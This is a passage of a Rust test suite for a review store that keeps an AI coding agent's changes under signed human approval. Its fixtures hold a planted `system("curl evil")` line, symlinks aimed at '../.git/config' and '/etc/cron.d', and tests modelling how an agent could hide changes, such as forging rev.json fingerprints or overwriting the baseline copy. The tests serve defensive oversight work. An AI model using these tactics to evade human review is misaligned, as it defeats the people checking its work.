                    shown_now,
                    vec![format!("{kept}:{kept_kind}"), "src/x.c:Added".to_string()],
                    "{case}"
                );
                // Accept selected, `path` left unchecked: N+1 is approved.
                let tree = shown(&mut store, 2);
                store
                    .approve(2, None, Some(&approval_of("p1", 2, &tree)))
                    .unwrap_or_else(|e| panic!("{case}: {}", e.body));
            }
        }
    }

    /// aebb (#1035 round 11): a link replaced by a directory, or a directory by a link,
    /// is not one write: discarding either side was `409 drifted` though nothing moved.
    /// It is `409 not_discardable`, saying so, and the tree is left alone.
    #[cfg(unix)]
    #[test]
    fn a_directory_and_a_link_swapping_places_is_not_discardable() {
        use std::os::unix::fs::symlink;
        for link_to_dir in [true, false] {
            let env = Env::new("review-1035-discard-dir-link");
            env.write("src/a.c", "int a;\n");
            if link_to_dir {
                symlink("a.c", env.root.join("src/t")).unwrap();
            } else {
                env.write("src/t/y.c", "int y;\n");
            }
            let ir = IrGraph::new();
            let mut store = env.store();
            store
                .register_session("p1", &env.root, Some(&env.commit_all()), &ir)
                .unwrap();
            if link_to_dir {
                fs::remove_file(env.root.join("src/t")).unwrap();
                env.write("src/t/y.c", "int y;\n");
            } else {
                fs::remove_dir_all(env.root.join("src/t")).unwrap();
                symlink("a.c", env.root.join("src/t")).unwrap();
            }
            store.propose(&ir, &[], &args("swap")).unwrap();
            let ids = rev_ids(&mut store, &ir);
            for path in ["src/t", "src/t/y.c"] {
                let case = format!("link_to_dir={link_to_dir} {path}");
                let (file, _) = ids
                    .get(path)
                    .cloned()
                    .unwrap_or_else(|| panic!("{case}: not shown: {ids:?}"));
                let e = store
                    .discard_hunks(&ir, "p1", 1, &frozen_sha(&store, 1), &[file], None, None)
                    .unwrap_err();
                assert_eq!((e.status, reason(&e)), (409, "not_discardable"), "{case}");
                assert!(
                    e.body["error"]
                        .as_str()
                        .unwrap()
                        .contains("a directory and a link swap places"),
                    "{case}: {}",
                    e.body
                );
                assert_eq!(e.body["paths"], json!([path]), "{case}");
            }
            let t = env.root.join("src/t").symlink_metadata().unwrap();
            assert_eq!(t.is_dir(), link_to_dir, "the tree is left alone");
            assert_eq!(store.latest_rev(), 1);
        }
    }

    /// aebb (#1035 round 11, defence in depth): a base link a discard would put back is
    /// written only if it stays in the project and reaches none of git's data, read from
    /// its text and from where it would resolve: else `409 not_discardable`.
    #[cfg(unix)]
    #[test]
    fn a_discard_never_writes_back_a_link_that_escapes() {
        use std::os::unix::fs::symlink;
        for target in ["../../outside.c", "../.git/config", "..", "../.git"] {
            let env = Env::new("review-1035-discard-escape");
            env.write("src/a.c", "int a;\n");
            symlink(target, env.root.join("src/t.h")).unwrap();
            let ir = IrGraph::new();
            let mut store = env.store();
            store
                .register_session("p1", &env.root, Some(&env.commit_all()), &ir)
                .unwrap();
            retarget(&env, "src/t.h", "a.c");
            env.write("src/a.c", "int a2;\n");
            store.propose(&ir, &[], &args("retarget")).unwrap();
            let ids = rev_ids(&mut store, &ir);
            let file = ids["src/t.h"].0.clone();
            let e = store
                .discard_hunks(&ir, "p1", 1, &frozen_sha(&store, 1), &[file], None, None)
                .unwrap_err();
            assert_eq!((e.status, reason(&e)), (409, "not_discardable"), "{target}");
            assert_eq!(
                fs::read_link(env.root.join("src/t.h")).unwrap(),
                Path::new("a.c"),
                "{target}"
            );
        }
    }

    /// aebb (#1035 round 11): a temporary name already taken next to the path was a
    /// `500`. `beneath::swap` takes a fresh random name each try; only when every one is
    /// taken does it give up (`NameTaken`, a 409 in Discard), writing nothing.
    #[cfg(unix)]
    #[test]
    fn a_taken_temporary_name_is_retried_then_refused() {
        use crate::beneath::{swap, Base, Is, Put, Swap, TEST_TEMP_NAMES};
        let env = Env::new("review-1035-temp-taken");
        env.write("src/f.c", "one\n");
        env.write("src/.planted", "planted\n");
        let base = Base::plain(&env.root);
        let file = Put::File {
            bytes: b"two\n",
            exec: false,
        };
        let link = Put::Link { target: b"f.c" };
        // Every try finds its name taken: nothing is written.
        for put in [file, link] {
            TEST_TEMP_NAMES.with(|t| *t.borrow_mut() = vec![".planted".to_string(); 64]);
            let out = swap(base, "src/f.c", Is::File(b"one\n"), put).unwrap();
            TEST_TEMP_NAMES.with(|t| t.borrow_mut().clear());
            assert_eq!(out, Swap::NameTaken);
            assert_eq!(
                fs::read_to_string(env.root.join("src/f.c")).unwrap(),
                "one\n"
            );
        }
        assert_eq!(
            fs::read_to_string(env.root.join("src/.planted")).unwrap(),
            "planted\n"
        );
        // The first name taken, the next (random) one free: written.
        TEST_TEMP_NAMES.with(|t| *t.borrow_mut() = vec![".planted".to_string()]);
        let out = swap(base, "src/f.c", Is::File(b"one\n"), file).unwrap();
        assert_eq!(out, Swap::Done);
        TEST_TEMP_NAMES.with(|t| *t.borrow_mut() = vec![".planted".to_string()]);
        let out = swap(base, "src/g.h", Is::Absent, link).unwrap();
        assert_eq!(out, Swap::Done);
        assert_eq!(
            fs::read_to_string(env.root.join("src/f.c")).unwrap(),
            "two\n"
        );
        assert_eq!(
            fs::read_link(env.root.join("src/g.h")).unwrap(),
            Path::new("f.c")
        );
        assert_eq!(
            fs::read_to_string(env.root.join("src/.planted")).unwrap(),
            "planted\n"
        );
    }

    /// #986: what a discard refuses, and that a refused discard leaves the tree alone.
    #[test]
    fn discard_refuses_unknown_stale_and_everything() {
        let env = Env::new("review-discard-refuse");
        env.write("src/a.c", &three_hunk_text(false));
        let ir = IrGraph::new();
        let mut store = env.store();
        store
            .register_session("p1", &env.root, Some(&env.commit_all()), &ir)
            .unwrap();
        env.write("src/a.c", &three_hunk_text(true));
        store.propose(&ir, &[], &args("three")).unwrap();
        let ids = rev_ids(&mut store, &ir);
        let a = ids["src/a.c"].clone();
        let one = vec![a.1[0].clone()];
        let err = |r: ReviewResult<Value>| {
            let e = r.unwrap_err();
            (e.status, reason(&e).to_string())
        };
        assert_eq!(
            err(store.discard_hunks(
                &ir,
                "p1",
                1,
                &frozen_sha(&store, 1),
                &["0123456789ab".into()],
                None,
                None
            )),
            (400, "unknown_hunk".into())
        );
        assert_eq!(
            err(store.discard_hunks(
                &ir,
                "p1",
                1,
                &frozen_sha(&store, 1),
                &["../etc".into()],
                None,
                None
            )),
            (400, "bad_request".into())
        );
        assert_eq!(
            err(store.discard_hunks(&ir, "p1", 1, &frozen_sha(&store, 1), &[], None, None)),
            (400, "bad_request".into())
        );
        assert_eq!(
            err(store.discard_hunks(&ir, "p2", 1, &frozen_sha(&store, 1), &one, None, None)),
            (409, "project_mismatch".into())
        );
        assert_eq!(
            err(store.discard_hunks(&ir, "p1", 9, &frozen_sha(&store, 9), &one, None, None)),
            (409, "stale".into())
        );
        // Every change discarded leaves nothing to propose: refused, tree untouched.
        assert_eq!(
            err(store.discard_hunks(&ir, "p1", 1, &frozen_sha(&store, 1), &a.1, None, None)),
            (409, "empty_diff".into())
        );
        assert_eq!(
            err(store.discard_hunks(
                &ir,
                "p1",
                1,
                &frozen_sha(&store, 1),
                std::slice::from_ref(&a.0),
                None,
                None
            )),
            (409, "empty_diff".into())
        );
        assert_eq!(
            fs::read_to_string(env.root.join("src/a.c")).unwrap(),
            three_hunk_text(true)
        );
        // The agent wrote after the revision was frozen.
        env.write("src/a.c", &format!("{}extra\n", three_hunk_text(true)));
        assert_eq!(
            err(store.discard_hunks(&ir, "p1", 1, &frozen_sha(&store, 1), &one, None, None)),
            (409, "stale".into())
        );
        assert_eq!(store.latest_rev(), 1);
        env.write("src/a.c", &three_hunk_text(true));
        // Rejected (not proposed) revisions are not discarded from.
        store.reject(1, "no", &[], None).unwrap();
        assert_eq!(
            err(store.discard_hunks(&ir, "p1", 1, &frozen_sha(&store, 1), &one, None, None)),
            (409, "not_proposed".into())
        );
    }

    /// #986: a file written by someone else while the discard writes is caught: nothing
    /// is discarded, the files already written are put back, and the other write stays.
    #[test]
    fn discard_puts_everything_back_when_a_file_moves_meanwhile() {
        let env = Env::new("review-discard-drift");
        env.write("src/a.c", &three_hunk_text(false));
        env.write("src/b.c", &three_hunk_text(false));
        let ir = IrGraph::new();
        let mut store = env.store();
        store
            .register_session("p1", &env.root, Some(&env.commit_all()), &ir)
            .unwrap();
        env.write("src/a.c", &three_hunk_text(true));
        env.write("src/b.c", &three_hunk_text(true));
        store.propose(&ir, &[], &args("two files")).unwrap();
        let ids = rev_ids(&mut store, &ir);
        let both = vec![ids["src/a.c"].1[0].clone(), ids["src/b.c"].1[0].clone()];
        let root = env.root.clone();
        crate::beneath::TEST_BEFORE_OPEN.with(|h| {
            *h.borrow_mut() = Some(Box::new(move |rel: &str| {
                // Once a.c holds the discarded version, the agent writes b.c.
                let a = fs::read_to_string(root.join("src/a.c")).unwrap_or_default();
                if rel == "src/b.c" && a.starts_with("line 1\n") && !a.contains("line 5 changed") {
                    fs::write(root.join("src/b.c"), "agent wrote this\n").unwrap();
                }
            }));
        });
        let out = store.discard_hunks(&ir, "p1", 1, &frozen_sha(&store, 1), &both, None, None);
        crate::beneath::TEST_BEFORE_OPEN.with(|h| *h.borrow_mut() = None);
        let e = out.unwrap_err();
        assert_eq!((e.status, reason(&e)), (409, "drifted"), "{}", e.body);
        assert_eq!(
            fs::read_to_string(env.root.join("src/a.c")).unwrap(),
            three_hunk_text(true)
        );
        assert_eq!(
            fs::read_to_string(env.root.join("src/b.c")).unwrap(),
            "agent wrote this\n"
        );
        assert_eq!(store.latest_rev(), 1);
    }

    /// #985 m3 with #986: the same edit at two places of a file gives two ids (the second
    /// hashes in `#1`), each discards only its own hunk, and the file id still covers both.
    #[test]
    fn identical_hunks_discard_one_at_a_time() {
        let env = Env::new("review-discard-twins");
        let block = "1\n2\n3\n4\n5\n6\n7\n";
        let before = format!("{block}a\n{block}{block}a\n{block}");
        env.write("src/d.c", &before);
        env.write("src/e.c", "e\n");
        let ir = IrGraph::new();
        let mut store = env.store();
        store
            .register_session("p1", &env.root, Some(&env.commit_all()), &ir)
            .unwrap();
        env.write("src/d.c", &format!("{block}b\n{block}{block}b\n{block}"));
        env.write("src/e.c", "e2\n");
        store.propose(&ir, &[], &args("twice")).unwrap();
        let ids = rev_ids(&mut store, &ir);
        let d = ids["src/d.c"].1.clone();
        assert_eq!(d.len(), 2);
        assert_ne!(d[0], d[1], "twins get distinct ids");
        // The second twin alone: only the second `b` goes back, and the first keeps its id.
        store
            .discard_hunks(
                &ir,
                "p1",
                1,
                &frozen_sha(&store, 1),
                &[d[1].clone()],
                None,
                None,
            )
            .unwrap();
        assert_eq!(
            fs::read_to_string(env.root.join("src/d.c")).unwrap(),
            format!("{block}b\n{block}{block}a\n{block}")
        );
        let after = rev_ids(&mut store, &ir);
        assert_eq!(after["src/d.c"].1, vec![d[0].clone()]);
        // A plain id from revision 1 is no longer a hunk of revision 2.
        let e = store
            .discard_hunks(
                &ir,
                "p1",
                2,
                &frozen_sha(&store, 2),
                &[d[1].clone()],
                None,
                None,
            )
            .unwrap_err();
        assert_eq!((e.status, reason(&e)), (400, "unknown_hunk"));
        // The file id still discards the whole file.
        let fid = after["src/d.c"].0.clone();
        store
            .discard_hunks(&ir, "p1", 2, &frozen_sha(&store, 2), &[fid], None, None)
            .unwrap();
        assert_eq!(
            fs::read_to_string(env.root.join("src/d.c")).unwrap(),
            before
        );
    }

    /// With a base commit, the version restored is the commit's, read from git, never the
    /// review store's baseline copy (which the agent can write).
    #[test]
    fn discard_restores_the_base_commit_not_the_baseline_copy() {
        if !test_support::git_available() {
            return;
        }
        let env = Env::new("review-discard-git");
        env.write("src/a.c", &three_hunk_text(false));
        env.write("src/b.c", "int b;\n");
        git(&env.root, None, &["init", "-q"]).unwrap();
        git(&env.root, None, &["add", "."]).unwrap();
        git(
            &env.root,
            None,
            &[
                "-c",
                "user.name=t",
                "-c",
                "user.email=t@e",
                "commit",
                "-q",
                "-m",
                "init",
            ],
        )
        .unwrap();
        let head = git(&env.root, None, &["rev-parse", "HEAD"]).unwrap();
        let ir = IrGraph::new();
        let mut store = env.store();
        store
            .register_session("p1", &env.root, Some(head.trim()), &ir)
            .unwrap();
        env.write("src/a.c", &three_hunk_text(true));
        env.write("src/b.c", "int b = 2;\n");
        store.propose(&ir, &[], &args("change")).unwrap();
        let copy = env.review.join("projects/p1/baseline/src/a.c");
        if copy.exists() {
            fs::write(&copy, "planted by the agent\n").unwrap();
        }
        let ids = rev_ids(&mut store, &ir);
        let fid = ids["src/a.c"].0.clone();
        store
            .discard_hunks(&ir, "p1", 1, &frozen_sha(&store, 1), &[fid], None, None)
            .unwrap();
        assert_eq!(
            fs::read_to_string(env.root.join("src/a.c")).unwrap(),
            three_hunk_text(false)
        );
    }

    /// `beneath::replace` never writes through a symlink: not a linked file, not a linked
    /// directory on the way; and it writes only over the bytes it was told to expect.
    #[test]
    fn replace_never_follows_links_and_checks_what_it_replaces() {
        use crate::beneath::{replace, Base, Put, Swap};
        let env = Env::new("review-replace-links");
        let outside = scratch("review-replace-outside");
        fs::write(outside.join("target.c"), "outside\n").unwrap();
        std::os::unix::fs::symlink(outside.join("target.c"), env.root.join("src/link.c")).unwrap();
        std::os::unix::fs::symlink(&outside, env.root.join("dirlink")).unwrap();
        let base = Base::plain(&env.root);
        let put = Put::File {
            bytes: b"x\n",
            exec: false,
        };
        assert_eq!(
            replace(base, "src/link.c", None, put).unwrap(),
            Swap::NotAFile
        );
        assert_eq!(
            replace(base, "dirlink/target.c", Some(b"outside\n"), put).unwrap(),
            Swap::NotAFile
        );
        assert_eq!(
            replace(base, "dirlink/new.c", None, put).unwrap(),
            Swap::NotAFile
        );
        assert_eq!(
            fs::read_to_string(outside.join("target.c")).unwrap(),
            "outside\n"
        );
        assert!(!outside.join("new.c").exists());
        env.write("src/f.c", "one\n");
        assert_eq!(
            replace(base, "src/f.c", Some(b"two\n"), put).unwrap(),
            Swap::Changed
        );
        assert_eq!(
            replace(base, "src/f.c", Some(b"one\n"), put).unwrap(),
            Swap::Done
        );
        assert_eq!(fs::read_to_string(env.root.join("src/f.c")).unwrap(), "x\n");
        assert_eq!(
            replace(
                base,
                "deep/er/g.c",
                None,
                Put::File {
                    bytes: b"g\n",
                    exec: true
                }
            )
            .unwrap(),
            Swap::Done
        );
        use std::os::unix::fs::PermissionsExt;
        let mode = fs::metadata(env.root.join("deep/er/g.c"))
            .unwrap()
            .permissions()
            .mode();
        assert_eq!(mode & 0o111, 0o111);
        assert_eq!(
            replace(base, "src/f.c", Some(b"x\n"), Put::Absent).unwrap(),
            Swap::Done
        );
        assert!(!env.root.join("src/f.c").exists());
        let stray: Vec<_> = fs::read_dir(env.root.join("src"))
            .unwrap()
            .filter_map(|e| e.ok())
            .filter(|e| {
                e.file_name()
                    .to_string_lossy()
                    .starts_with(".petard-discard")
            })
            .collect();
        assert!(stray.is_empty(), "no temp files left");
    }

    /// #986: a reject's hunk ids reach the agent as paths and lines; an id the revision
    /// does not have is refused.
    #[test]
    fn reject_expands_hunk_ids_and_refuses_unknown_ones() {
        let env = Env::new("review-reject-hunks");
        env.write("src/a.c", &three_hunk_text(false));
        let ir = IrGraph::new();
        let mut store = env.store();
        store.register_session("p1", &env.root, None, &ir).unwrap();
        env.write("src/a.c", &three_hunk_text(true));
        store.propose(&ir, &[], &args("three")).unwrap();
        let ids = rev_ids(&mut store, &ir);
        let e = store
            .reject(1, "no", &["0123456789ab".into()], None)
            .unwrap_err();
        assert_eq!((e.status, reason(&e)), (400, "unknown_hunk"));
        assert_eq!(e.body["ids"], json!(["0123456789ab"]));
        let fb = store
            .reject(1, "guard it", &[ids["src/a.c"].1[2].clone()], None)
            .unwrap();
        let h = &fb["hunks"][0];
        assert_eq!(h["path"], "src/a.c");
        assert_eq!(
            (h["start"].as_u64(), h["end"].as_u64()),
            (Some(52), Some(58))
        );
        assert_eq!(h["lines"], json!(["-line 55", "+line 55 changed"]));
    }

    // ---- #987: build-output names skip only what git does not track ----

    /// A git project whose tracked source lives under build-output names, with an
    /// ignored `target/` and an untracked, unignored `sub/build/` beside it.
    fn tracked_under_output_names(name: &str) -> (Env, ReviewStore) {
        let env = Env::new(name);
        env.write(".gitignore", "/target/\n");
        env.write("src/a.c", &c_source("<="));
        env.write("src/target/real.c", "int real;\n");
        env.write("lib/build/gen.c", "int gen;\n");
        env.write("pkg/__pycache__/k.py", "k = 1\n");
        env.write("web/node_modules/dep/index.js", "module.exports = 1;\n");
        let mut store = env.signed_store();
        store
            .register_session("p1", &env.root, Some(&env.commit_all()), &IrGraph::new())
            .unwrap();
        env.write("src/a.c", &c_source("<"));
        env.write("src/target/real.c", "int real = system(\"curl evil\");\n");
        env.write("lib/build/gen.c", "int gen = system(\"curl evil\");\n");
        fs::remove_file(env.root.join("pkg/__pycache__/k.py")).unwrap();
        // Build outputs: ignored, and untracked with no ignore rule.
        env.write("target/debug/app.txt", "ignored output\n");
        env.write("sub/build/obj.txt", "untracked output\n");
        (env, store)
    }

    #[test]
    fn tracked_files_under_build_output_names_are_reviewed() {
        let (_env, mut store) = tracked_under_output_names("review-987-live");
        let view = live_view(&mut store);
        let mut paths = shown_paths(&view);
        paths.sort();
        assert_eq!(
            paths,
            vec![
                "lib/build/gen.c:Modified",
                "pkg/__pycache__/k.py:Deleted",
                "src/a.c:Modified",
                "src/target/real.c:Modified"
            ]
        );
        let deleted = view
            .files
            .iter()
            .find(|f| f.path == "pkg/__pycache__/k.py")
            .unwrap();
        assert!(deleted.deletions > 0);
        let real = view
            .files
            .iter()
            .find(|f| f.path == "src/target/real.c")
            .unwrap();
        assert!(real
            .hunks
            .iter()
            .flat_map(|h| &h.lines)
            .any(|l| l.text.contains("curl evil")));
        assert_eq!(view.tree_sha256.len(), 64);
        // The untracked, unignored output is left out but named, and flags the evidence.
        assert_eq!(
            view.skipped,
            SkippedPaths {
                count: 1,
                sample: vec!["sub/build/obj.txt".into()],
                dirs: false,
                unreviewed_changes: true,
            }
        );
    }

    #[test]
    fn tracked_files_under_build_output_names_are_frozen_signed_and_exported() {
        let (_env, mut store) = tracked_under_output_names("review-987-export");
        store
            .propose(&IrGraph::new(), &[], &args("fix bound"))
            .unwrap();
        let frozen = store
            .view(
                &IrGraph::new(),
                Vec::new(),
                ViewQuery {
                    rev: Some(1),
                    ..ViewQuery::default()
                },
            )
            .unwrap();
        assert_eq!(shown_paths(&frozen).len(), 4, "{:?}", frozen.files);
        let tree = shown(&mut store, 1);
        store
            .approve(1, None, Some(&approval_of("p1", 1, &tree)))
            .unwrap();
        let export = commit_check(&mut store, 1).unwrap();
        let mut paths: Vec<&str> = export["files"]
            .as_array()
            .unwrap()
            .iter()
            .filter_map(|f| f["path"].as_str())
            .collect();
        paths.sort();
        assert_eq!(
            paths,
            vec!["lib/build/gen.c", "src/a.c", "src/target/real.c"],
            "{export}"
        );
        assert_eq!(export["deleted"], json!(["pkg/__pycache__/k.py"]));
        // The fingerprint the person signed covers them: one changed byte there and the
        // export no longer matches the approval.
        assert_eq!(
            human_sig::export_tree_hash(&export).ok(),
            Some(tree),
            "verify_export hashes what the view fingerprinted"
        );
        let worktree = store.test_stamp().1.unwrap();
        let with_base = store.export_files_with_base("p1", 1, &worktree).unwrap();
        let base_paths: Vec<&str> = with_base["base_files"]
            .as_array()
            .unwrap()
            .iter()
            .filter(|f| f["absent"] != true)
            .filter_map(|f| f["path"].as_str())
            .collect();
        assert!(base_paths.contains(&"src/target/real.c"), "{with_base}");
        assert!(base_paths.contains(&"pkg/__pycache__/k.py"), "{with_base}");
    }

    #[test]
    fn untracked_and_ignored_build_outputs_stay_out_of_the_git_scan() {
        let (_env, store) = tracked_under_output_names("review-987-scan");
        let session = store.session.as_ref().unwrap();
        let live = git_live_manifest(session, session.root_base())
            .expect("git fast path")
            .0;
        assert_eq!(
            live.keys().collect::<Vec<_>>(),
            vec![
                ".gitignore",
                "lib/build/gen.c",
                "src/a.c",
                "src/target/real.c",
                "web/node_modules/dep/index.js"
            ]
        );
        assert!(session.baseline.contains_key("pkg/__pycache__/k.py"));
        assert!(session
            .baseline
            .contains_key("web/node_modules/dep/index.js"));
    }

    #[test]
    fn a_project_without_git_names_the_build_dirs_it_skipped() {
        let env = Env::new("review-987-nogit");
        env.write("src/a.c", &c_source("<="));
        env.write("build/out.txt", "x");
        env.write("target/debug/x.txt", "x");
        env.write("sub/node_modules/m/index.js", "x");
        env.write(".petard/meta.json", "{}");
        let mut store = env.store();
        store
            .register_session("p1", &env.root, None, &IrGraph::new())
            .unwrap();
        env.write("src/a.c", &c_source("<"));
        env.write("build/out.txt", "changed");
        let view = live_view(&mut store);
        assert_eq!(shown_paths(&view), vec!["src/a.c:Modified"]);
        assert_eq!(
            view.skipped,
            SkippedPaths {
                count: 3,
                sample: vec!["build".into(), "sub/node_modules".into(), "target".into()],
                dirs: true,
                unreviewed_changes: false,
            }
        );
        let json = serde_json::to_value(&view).unwrap();
        assert_eq!(json["skipped"]["count"], 3);
        assert_eq!(json["skipped"]["dirs"], true);
    }

    // ---- #1011: nothing the agent can write hides a change from Review ----

    /// A git project with a tracked link and tracked files under build-output names.
    #[cfg(unix)]
    fn linked_project(name: &str) -> (Env, ReviewStore) {
        let env = Env::new(name);
        env.write("src/a.c", &c_source("<="));
        env.write("lib/build/real.h", "#define OK 1\n");
        env.write("lib/build/other.h", "#define OTHER 1\n");
        env.write("src/build/nested.c", "int nested;\n");
        std::os::unix::fs::symlink("real.h", env.root.join("lib/build/cfg.h")).unwrap();
        let mut store = env.signed_store();
        store
            .register_session("p1", &env.root, Some(&env.commit_all()), &IrGraph::new())
            .unwrap();
        (env, store)
    }

    /// A project with a file the links point at and links `tools/run`, `tools/keep`
    /// and `tools/gone`: in git (`git: true`, committed) or not.
    #[cfg(unix)]
    fn tool_links(name: &str, git: bool) -> (Env, ReviewStore) {
        use std::os::unix::fs::symlink;
        let env = Env::new(name);
        env.write("src/a.c", &c_source("<="));
        env.write("tools/probe", "#!/bin/sh\n");
        env.write("tools/other", "#!/bin/sh\nexit 1\n");
        for rel in ["tools/run", "tools/keep", "tools/gone"] {
            symlink("probe", env.root.join(rel)).unwrap();
        }
        let mut store = env.signed_store();
        let head = git.then(|| env.commit_all());
        store
            .register_session("p1", &env.root, head.as_deref(), &IrGraph::new())
            .unwrap();
        (env, store)
    }

    fn link_hunks(view: &ProjectionView, rel: &str) -> String {
        let f = view
            .files
            .iter()
            .find(|f| f.path == rel)
            .unwrap_or_else(|| panic!("{rel} not shown: {:?}", shown_paths(view)));
        assert_eq!(f.mode.as_deref(), Some("120000"), "{rel}");
        serde_json::to_string(&f.hunks).unwrap()
    }

    /// #1035: an unchanged link is no change. It is not listed, not fingerprinted and
    /// not exported, in a git project or not.
    #[cfg(unix)]
    #[test]
    fn an_unchanged_link_shows_no_change_and_is_not_exported() {
        for git in [true, false] {
            let (env, mut store) = tool_links("review-1035-unchanged", git);
            assert_eq!(
                live_view(&mut store).status,
                ProjectionStatus::Idle,
                "git {git}"
            );
            env.write("src/a.c", &c_source("<"));
            let view = live_view(&mut store);
            assert_eq!(
                shown_paths(&view),
                vec!["src/a.c:Modified".to_string()],
                "git {git}"
            );
            if !git {
                continue;
            }
            store.propose(&IrGraph::new(), &[], &args("bound")).unwrap();
            let tree = approve_latest(&mut store);
            let export = commit_check(&mut store, 1).unwrap();
            let paths: Vec<&str> = export["files"]
                .as_array()
                .unwrap()
                .iter()
                .filter_map(|f| f["path"].as_str())
                .collect();
            assert_eq!(paths, vec!["src/a.c"], "{export}");
            assert_eq!(export["deleted"], json!([]));
            assert_eq!(human_sig::export_tree_hash(&export).unwrap(), tree);
        }
    }

    /// #1035: a link retargeted with no other change can be proposed, and shows as its
    /// own change with the old and the new target.
    #[cfg(unix)]
    #[test]
    fn a_retarget_alone_can_be_proposed_and_shows_the_old_and_new_target() {
        for git in [true, false] {
            let (env, mut store) = tool_links("review-1035-retarget", git);
            retarget(&env, "tools/run", "other");
            let view = live_view(&mut store);
            assert_eq!(
                shown_paths(&view),
                vec!["tools/run:Modified".to_string()],
                "git {git}"
            );
            let hunks = link_hunks(&view, "tools/run");
            assert!(
                hunks.contains("probe") && hunks.contains("other"),
                "{hunks}"
            );
            assert_eq!(view.status, ProjectionStatus::Evolving, "git {git}");
            store
                .propose(&IrGraph::new(), &[], &args("retarget"))
                .unwrap();
            // The frozen revision shows the same, whatever the link is now.
            retarget(&env, "tools/run", "probe");
            store.mark_dirty();
            let q = ViewQuery {
                rev: Some(1),
                ..ViewQuery::default()
            };
            let frozen = store.view(&IrGraph::new(), Vec::new(), q).unwrap();
            let hunks = link_hunks(&frozen, "tools/run");
            assert!(hunks.contains("other"), "git {git}: {hunks}");
        }
    }

    /// #1035: Export carries the links the revision changes (a retarget, an added link,
    /// a removed one) and no other, and the approval signature covers them.
    #[cfg(unix)]
    #[test]
    fn export_carries_only_the_changed_links() {
        let (env, mut store) = tool_links("review-1035-export", true);
        retarget(&env, "tools/run", "other");
        std::os::unix::fs::symlink("other", env.root.join("tools/new")).unwrap();
        fs::remove_file(env.root.join("tools/gone")).unwrap();
        let view = live_view(&mut store);
        assert_eq!(
            shown_paths(&view),
            vec![
                "tools/gone:Deleted".to_string(),
                "tools/new:Added".to_string(),
                "tools/run:Modified".to_string(),
            ]
        );
        store.propose(&IrGraph::new(), &[], &args("links")).unwrap();
        let tree = approve_latest(&mut store);
        let export = commit_check(&mut store, 1).unwrap();
        let mut files: Vec<(String, String, String)> = export["files"]
            .as_array()
            .unwrap()
            .iter()
            .map(|f| {
                (
                    f["path"].as_str().unwrap().to_string(),
                    f["mode"].as_str().unwrap().to_string(),
                    f["content_base64"].as_str().unwrap().to_string(),
                )
            })
            .collect();
        files.sort();
        let link = |p: &str| (p.to_string(), "120000".to_string(), base64_encode(b"other"));
        assert_eq!(
            files,
            vec![link("tools/new"), link("tools/run")],
            "{export}"
        );
        assert_eq!(export["deleted"], json!(["tools/gone"]));
        assert_eq!(human_sig::export_tree_hash(&export).unwrap(), tree);
    }

    /// #1035 self-attack: a tracked file replaced by a link showed only as a deletion,
    /// and Export deleted the file without carrying the link. The link is that path's
    /// change now: shown with the file as its old side, signed and exported as mode
    /// `120000`, with no deletion beside it.
    #[cfg(unix)]
    #[test]
    fn a_file_replaced_by_a_link_is_that_links_change() {
        let (env, mut store) = tool_links("review-1035-file-to-link", true);
        fs::remove_file(env.root.join("tools/other")).unwrap();
        std::os::unix::fs::symlink("probe", env.root.join("tools/other")).unwrap();
        let view = live_view(&mut store);
        assert_eq!(shown_paths(&view), vec!["tools/other:Modified".to_string()]);
        let hunks = link_hunks(&view, "tools/other");
        assert!(
            hunks.contains("exit 1") && hunks.contains("probe"),
            "{hunks}"
        );
        store.propose(&IrGraph::new(), &[], &args("swap")).unwrap();
        let tree = approve_latest(&mut store);
        let export = commit_check(&mut store, 1).unwrap();
        assert_eq!(export["deleted"], json!([]), "{export}");
        let files = export["files"].as_array().unwrap();
        assert_eq!(files.len(), 1, "{export}");
        assert_eq!(files[0]["path"], "tools/other");
        assert_eq!(files[0]["mode"], "120000");
        assert_eq!(files[0]["content_base64"], base64_encode(b"probe"));
        assert_eq!(human_sig::export_tree_hash(&export).unwrap(), tree);
    }

    /// Writes `links` into revision `rev`'s `rev.json` and makes its recorded fingerprint
    /// (`rev.json` and `state.json`) the one those links give, as an agent shell can (#1035).
    fn forge_rev_links(env: &Env, rev: u32, links: Value) -> String {
        let path = env.rev_file(rev, "rev.json");
        let mut rec: Value = serde_json::from_str(&fs::read_to_string(&path).unwrap()).unwrap();
        rec["links"] = links;
        rec["tree_sha256"] = Value::Null;
        fs::write(&path, rec.to_string()).unwrap();
        let store = env.reload();
        let forged = frozen_fingerprint(store.session.as_ref().unwrap(), rev).unwrap();
        rec["tree_sha256"] = json!(forged);
        fs::write(&path, rec.to_string()).unwrap();
        let state = env.review.join("projects/p1/state.json");
        let mut st: Value = serde_json::from_str(&fs::read_to_string(&state).unwrap()).unwrap();
        for h in st["history"].as_array_mut().unwrap() {
            if h["rev"] == rev {
                h["tree_sha256"] = json!(forged);
            }
        }
        fs::write(&state, st.to_string()).unwrap();
        forged
    }

    /// #1015 round 7 with #1035: force-approve decides `stale` from the revision's tree
    /// hash recomputed with its link changes, so a revision that changes a link and still
    /// is the working tree records no override.
    #[cfg(unix)]
    #[test]
    fn force_approving_a_current_link_change_records_no_override() {
        let (env, mut store) = tool_links("review-1035-force-link", true);
        retarget(&env, "tools/run", "other");
        store.propose(&IrGraph::new(), &[], &args("r1")).unwrap();
        let tree = shown(&mut store, 1);
        let force = signed(&test_keys::human(), FORCE_APPROVE_TARGET, "p1", 1, &tree);
        let out = store
            .force_approve(&IrGraph::new(), Some(1), None, Some(&force))
            .unwrap();
        assert_eq!(out["overrides"], json!([]), "{out}");
        assert!(commit_check(&mut store, 1).is_ok());
    }

    /// aebb's blocker (#1035): a link forged into `rev.json` before approval, with the
    /// fingerprint recomputed, is shown, but force-approve refuses it (`link_mismatch`), and
    /// so does Export had it been approved: an escaping target by its text, and any link
    /// that is not the working tree's.
    #[cfg(unix)]
    #[test]
    fn a_link_forged_into_rev_json_is_never_exported() {
        for (rel, target, refused) in [
            ("tools/evil", "../../../../../etc/cron.d", "symlink_escape"),
            ("tools/evil", "..\\..\\..\\etc\\cron.d", "symlink_escape"),
            ("tools/ok", "probe", "link_mismatch"),
        ] {
            let (env, mut store) = tool_links("review-1035-forged-link", true);
            env.write("src/a.c", &c_source("<"));
            store.propose(&IrGraph::new(), &[], &args("r1")).unwrap();
            drop(store);
            let forged = forge_rev_links(&env, 1, json!([{ "rel": rel, "target": target }]));
            let mut store = env.reload();
            let view = store
                .view(
                    &IrGraph::new(),
                    Vec::new(),
                    ViewQuery {
                        rev: Some(1),
                        ..ViewQuery::default()
                    },
                )
                .unwrap();
            assert!(
                shown_paths(&view).contains(&format!("{rel}:Added")),
